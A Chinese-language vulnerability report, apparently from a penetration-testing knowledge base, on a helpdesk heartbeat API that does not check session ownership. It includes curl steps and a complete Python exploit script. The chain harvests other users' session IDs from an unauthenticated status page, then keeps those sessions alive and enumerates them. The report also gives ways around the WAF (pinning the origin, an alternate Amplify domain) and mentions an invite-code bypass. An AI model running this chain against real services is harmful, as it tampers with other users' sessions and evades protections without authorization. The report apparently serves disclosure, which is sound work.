# 客服 helpdesk/heartbeat 缺失会话归属校验（跨用户会话保活 / 在线会话枚举）

## 一、结论

`POST /api/v1/helpdesk/heartbeat` 只校验「请求方是否已认证」，**完全不校验请求体里的 SessionId 是否属于调用者**。

同一个已认证低权账号 token 下：

| 测试对象 | 结果 |
|---|---|
| 本人的 SessionId | 200 / 13B `{"errcode":0}`（sha256 前缀 d62567948892，重复 2 次逐字节一致） |
| **他人真实 SessionId × 33** | **33/33 全部 200 / 13B `{"errcode":0}`，与本人响应逐字节相同** |
| 同形随机 32hex+serviceCode × 33 | 0/33 命中，全部 `400 / 8xB {"errcode":400,"errmsg":"Invalid session id: <值>"}` |
| 不发 Authorization 头 | `403 / 85B {"errcode":403,"errmsg":"Only authenticated accounts are eligble for help sessions."}` |

判据：`errcode:0` **严格等价于「该会话在服务端真实存在」**，与「是否属于调用者」无关。33/33 与 0/33 的二分排除了两种替代解释——「所有 SessionId 都被放行」和「只是格式校验」。

由此成立三项能力：

- **a) 跨用户会话保活/续期**：`StartHeartbeat=true` 表明服务端据此重置会话活跃期。对任意他人会话持续发心跳即可阻止其被超时回收 —— 这是对他人会话状态的**写操作**，不是纯读取。
- **b) 在线会话存在性 oracle**：`errcode:0` / `400 Invalid session id` 是干净的两态，可零成本批量判定任意 SessionId 是否存在。实测从 `/status` 抓到的历史 HD 值至今全部有效，说明服务端不做过期回收。
- **c) 前置极低**：一枚自助注册的非商户账号 token（零 KYC、verifiedLevel=0 即可）＋ 一个**零凭据**运维状态页提供的会话 ID。两段各自公开的信息组合即得跨用户会话控制面。

> 同一链路的 SessionId 来源面（`chat.<brand>/status` 零鉴权泄露 AWS 主机名/私有 IP/真实用户会话 ID）已单独入库，见 kb#28736。

## 二、前置条件

1. 一枚任意自助注册的低权账号会话 token。用前先 `GET /api/v1/account/profile` 验活（期望 200 / 352B，`verifiedLevel=0`、非商户）。
2. 处于营业窗口内。窗口外 `POST /api/v1/helpdesk/start` 返回 `errcode 301`（本实例实测窗口 01:00–16:00Z）；窗口内返回 200 且带 `SessionId`。
3. SessionId 结构：**32 位十六进制 + serviceCode**（本实例 `serviceCode=8888`，即 `<32hex>8888`）。
4. 他人 SessionId 来源：`GET https://chat.<brand>/status`（零凭据、无需登录）的运维日志行
   `[2026-11-12T18:32:41.175Z] [INFO] [HDa39877abea8f4409a4ada754d187ed2e] Socket closed.`
   取 `[HD` 之后 32 位 hex，尾部拼 `serviceCode` 即得 REST 所需的 SessionId。
5. 信道：`requests(trust_env=False)` 或 `curl --noproxy '*'` 直连。主域挂 CloudFront WAF 时，改用同源 AWS Amplify 分支域 `https://<branch>.<appid>.amplifyapp.com`（同一后端，逐字节同响应）；也可 `--resolve api.<api_domain>:443:<origin_ip>` 钉源站。

## 三、复现步骤

### 0) token 验活

```bash
curl -sS -k --http1.1 --noproxy '*' -D- \
  -H "Authorization: Bearer $TOK" \
  https://api.<api_domain>/api/v1/account/profile
# 期望 200 / 352B：{"data":{"email":"...","referralCode":"...","verifiedLevel":0,...},"errcode":0}
```

### 1) 确认营业窗口 + 取本人 SessionId（阳性基线）

```bash
curl -sS -k --http1.1 --noproxy '*' -X POST \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  --data-binary '{"serviceCode":"8888"}' \
  https://api.<api_domain>/api/v1/helpdesk/start
# 200 / 555B
# {"SessionId":"<32hex>8888","ChatId":"<base64>","WelcomeMessageId":<n>,
#  "Welcome":"Dear Trader, ...","StartHeartbeat":true,"Options":[]}
# errcode 301 ⇒ 不在营业窗口，本条不成立（等窗口）
```

### 2) 零凭据取他人 SessionId

```bash
curl -sS -k --noproxy '*' https://chat.<brand>/status | \
  grep -oE '\[HD[0-9a-f]{32}\]' | sort -u
# 200 / ~36KB 纯文本，80 条日志、数十个唯一 HD 值
# SessionId = <HD 后 32hex> + "8888"
```

### 3) 决定性归属差分（核心）

```bash
# 阳性：他人 SessionId，非调用者本人
curl -sS -k --http1.1 --noproxy '*' -X POST \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  --data-binary '{"SessionId":"<他人32hex>8888"}' \
  https://api.<api_domain>/api/v1/helpdesk/heartbeat
# 200 / 13B  {"errcode":0}

# 阴性：同形随机值
curl -sS -k --http1.1 --noproxy '*' -X POST \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  --data-binary '{"SessionId":"<随机32hex>8888"}' \
  https://api.<api_domain>/api/v1/helpdesk/heartbeat
# 400 / 8xB  {"errcode":400,"errmsg":"Invalid session id: <值>"}
```

判读：他人真实值全中、随机值全灭 ⇒ 归属校验缺失。若随机值也返回 `errcode:0`，说明该口对所有值放行（oracle 不成立，结论要降级为「无校验的写入口」）；若他人真实值返回 400，说明已修复或 SessionId 拼接规则变了。

### 4) 阴性对照（证明缺口在认证之后）

```bash
curl -sS -k --http1.1 --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  --data-binary '{"SessionId":"<他人32hex>8888"}' \
  https://api.<api_domain>/api/v1/helpdesk/heartbeat
# 403 / 85B {"errcode":403,"errmsg":"Only authenticated accounts are eligble for help sessions."}
```

附加形态对照（判定入参结构）：裸 32hex 不带 serviceCode → `400 Invalid session id`；空串 → `400 Bad Request`；乱码 → `400 Invalid session id`。

### 5) 附带解出的同族契约（支撑后续边界判定）

- `helpdesk/text` 真实 DTO = `{SessionId, Text, Type}`；`Type=1` → `200/13B {"errcode":0}`（对**自己的**会话连发 3 次均成功）；`Type=0/2/3/4/9/-1` → `400/52B "Unsupported message type."`；缺 Type → `400/38B Bad Request`。
- 真实 action 面只有：`start / text / heartbeat / image / leave / loan`。`control / history / messages / list / records / send / close` 等 30 个词全部 404 JSON（上游文档若写 helpdesk/control、helpdesk/history，实测不存在）。
- `helpdesk/leave` 只认 SessionId（对本人会话 → `200/13B errcode 0`）⇒ **终止他人会话的能力在 DTO 层同样具备**，但因破坏性未实测。
- `helpdesk/loan` 只认 OrderUid：字符串 → `400 "OrderUid is invalid."`；数字型 → `404/0B`（过校验但查不到）。

## 四、判据汇总

| 观察 | 含义 |
|---|---|
| 他人真实 SessionId → 200 `errcode:0`，且与本人会话响应**逐字节相同**（同 sha256） | 服务端不区分归属 ⇒ 归属校验缺失 |
| 同形随机值 0/N 命中，全部 `400 Invalid session id` | 排除「统一放行」「仅格式校验」⇒ `errcode:0` 是会话存在性真值 |
| 无 Authorization → 403 | 缺口位于认证之后，需要一枚低权 token（不是零凭据可达） |
| `StartHeartbeat:true` | 心跳确为会话活跃期续期语义 ⇒ 属对他人状态的写操作 |

## 五、失败时的常见原因

1. **`helpdesk/start` 回 errcode 301**：不在营业窗口，整条链不可测。
2. **403 Only authenticated accounts...**：Authorization 头写了但 token 无效，或用了 `token:` 之类错误头名 —— 本接口只认 `Authorization: Bearer <token>`。
3. **所有 SessionId（含随机值）都 400**：serviceCode 拼错（不是站点默认值），或 `/status` 页面已不再输出 `[HD<32hex>]` 格式。
4. **所有 SessionId（含随机值）都 errcode:0**：该实例对该 action 整体放行，oracle 判据失效，此时只能证明「无校验写入口」而不能证明「可枚举会话」。
5. **全阴性 / 连接异常**：走了平台 mitm 代理。必须 `--noproxy '*'` 或 `trust_env=False`；主域被 WAF 拦时换 amplify 分支域或 `--resolve` 钉源站。
6. **别的实例拿不到 token**：注册门可能是邀请码硬门。同类站点常见「邀请码 = u + 公开数字用户 ID」的可预测绕过（本目标对应条目 kb#28878）。

## 六、边界（如实，未证明的部分）

- **未证明可读取他人会话消息正文**。已穷尽的读取路径全部阴性：`GET /api/v1/chat?id=<任意值>` 恒 `404/0B`（22 个第二参数名 × 3 值、8 种路径式写法、WelcomeMessageId ±1）、`POST /api/v1/chat` 恒 `500/36B` 死 handler、socket 信道 9 组 chat 值全部在 0.35–0.4s 内被踢且零事件。因此本条按 high 交付而非 critical。
- 未对他人会话调用 `helpdesk/text`（会向真实用户投递消息）与 `helpdesk/leave`（会终止真实用户会话）—— 属纪律红线内主动放弃。

## 七、复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""客服 helpdesk/heartbeat 缺失会话归属校验（跨用户会话保活 / 在线会话枚举）

用法:
  python3 helpdesk_heartbeat_bola.py \
      --base https://api.<api_domain> \
      --token <LOW_PRIV_TOKEN> \
      --status https://chat.<brand>/status \
      [--service 8888] [--n 8]
"""
import argparse, json, random, sys
import requests

requests.packages.urllib3.disable_warnings()
S = requests.Session()
S.trust_env = False  # 关掉环境代理，否则会假阴性


def post(base, path, token=None, body=None):
    h = {"Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    r = S.post(base.rstrip("/") + path, headers=h, json=body or {}, verify=False, timeout=20)
    return r.status_code, r.content


def get(base, path, token=None):
    h = {}
    if token:
        h["Authorization"] = "Bearer " + token
    r = S.get(base.rstrip("/") + path, headers=h, verify=False, timeout=25)
    return r.status_code, r.text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://api.<api_domain> 或等价 amplify 分支域")
    ap.add_argument("--token", required=True, help="一枚任意低权账号 token")
    ap.add_argument("--status", required=True, help="https://chat.<brand>/status 运维状态页")
    ap.add_argument("--service", default="8888", help="serviceCode（SessionId 尾部）")
    ap.add_argument("--n", type=int, default=8, help="取多少个他人 SessionId 做阳性")
    a = ap.parse_args()

    # 0) token 验活
    st, txt = get(a.base, "/api/v1/account/profile", a.token)
    print("[0] GET /api/v1/account/profile -> %s | %dB | %s" % (st, len(txt), txt[:160]))
    if st != 200:
        sys.exit("token 无效或信道错（应为 200）")

    # 1) 营业窗口 + 本人 SessionId
    st, b = post(a.base, "/api/v1/helpdesk/start", a.token, {"serviceCode": a.service})
    print("[1] POST /api/v1/helpdesk/start -> %s | %dB | %s" % (st, len(b), b[:220]))
    me = ""
    try:
        me = json.loads(b).get("SessionId", "")
    except Exception:
        pass
    print("    my SessionId =", me or "(空 / errcode 301 ⇒ 不在营业窗口)")

    # 2) 零凭据抓他人 SessionId
    st, txt = get(a.status, "/status")
    inner = set()
    for line in txt.splitlines():
        i = line.find("[HD")
        if i < 0:
            continue
        hx = line[i + 3:i + 35]
        if len(hx) == 32 and all(c in "0123456789abcdefABCDEF" for c in hx):
            inner.add(hx.lower())
    if me:
        inner.discard(me[:32].lower())
    others = sorted(inner)[:a.n]
    print("[2] GET /status -> %s | %dB | 唯一 HD %d 个，取 %d 个" % (st, len(txt), len(inner), len(others)))
    if not others:
        sys.exit("没抓到他人 SessionId（/status 格式变了或已被修）")

    # 3) 阳性
    hit = 0
    for hx in others:
        sid = hx + a.service
        st, b = post(a.base, "/api/v1/helpdesk/heartbeat", a.token, {"SessionId": sid})
        ok = st == 200 and b'"errcode":0' in b
        hit += ok
        print("    %s -> %s | %dB | %s" % (sid, st, len(b), b.decode("utf-8", "replace")[:80]))
    print("[3] 他人真实 SessionId 命中 %d/%d" % (hit, len(others)))

    # 4) 阴性：同形随机
    fp = 0
    for _ in range(len(others)):
        sid = "%032x" % random.getrandbits(128) + a.service
        st, b = post(a.base, "/api/v1/helpdesk/heartbeat", a.token, {"SessionId": sid})
        fp += st == 200 and b'"errcode":0' in b
    print("[4] 随机 SessionId 误报 %d/%d（期望 0）" % (fp, len(others)))

    # 5) 阴性：无 Authorization
    st, b = post(a.base, "/api/v1/helpdesk/heartbeat", None, {"SessionId": others[0] + a.service})
    print("[5] 无 Authorization -> %s | %dB | %s" % (st, len(b), b.decode("utf-8", "replace")[:100]))

    print()
    if hit == len(others) and fp == 0:
        print("结论: heartbeat 不校验 SessionId 归属 ⇒ 可对他人客服会话续活/枚举")
    else:
        print("结论: 判据未成立（查营业窗口 / serviceCode / /status 来源）")


if __name__ == "__main__":
    main()
```